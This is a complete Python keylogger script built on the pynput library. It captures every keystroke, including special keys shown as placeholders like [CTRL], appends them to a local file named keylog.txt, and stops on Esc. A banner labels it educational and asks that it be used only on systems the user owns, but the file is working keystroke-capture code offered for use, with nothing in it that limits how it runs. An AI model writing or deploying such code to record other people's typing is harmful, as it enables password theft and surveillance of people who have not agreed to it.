from pynput import keyboard

LOG_FILE = "keylog.txt"

def on_press(key):
    """
    This function is called when a key is pressed.
    It logs the key to a file.
    """
    try:
        
        log_message = f"{key.char}" 
    except AttributeError:
        if key == keyboard.Key.space:
            log_message = " " 
        elif key == keyboard.Key.enter:
            log_message = "\n"  
        elif key == keyboard.Key.tab:
            log_message = "[TAB]" 
        elif key == keyboard.Key.backspace:
            log_message = "[BACKSPACE]" 
        elif key == keyboard.Key.shift_l or key == keyboard.Key.shift_r:
            log_message = ""
        elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
            log_message = "[ALT]"
        elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
            log_message = "[CTRL]"
        elif key == keyboard.Key.esc:
            log_message = "[ESC]"
        else:
            log_message = f"[{key.name.upper()}]"
            
    with open(LOG_FILE, "a", encoding="utf-8") as f: 
        f.write(log_message)
    
    


def on_release(key):
    """
    This function is called when a key is released.
    It's used here to define a stop condition for the keylogger.
    """
    
    if key == keyboard.Key.esc:
        print(f"\nKeylogger stopped. Keystrokes logged to {LOG_FILE}")
        return False

def start_keylogger():
    """
    Starts the keyboard listener.
    """
    print(f"Keylogger started. Press 'Esc' to stop. Logging to {LOG_FILE}")
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

if __name__ == "__main__":
    main_message = """
######################################################
#              BASIC PYTHON KEYLOGGER                #
#                                                    #
#    WARNING: For educational purposes ONLY.         #
#    Use responsibly and ONLY on systems you own     #
#    and have explicit permission to monitor.        #
#                                                    #
#    Press 'Esc' key to stop the keylogger.          #
######################################################
"""
    print(main_message)
    start_keylogger()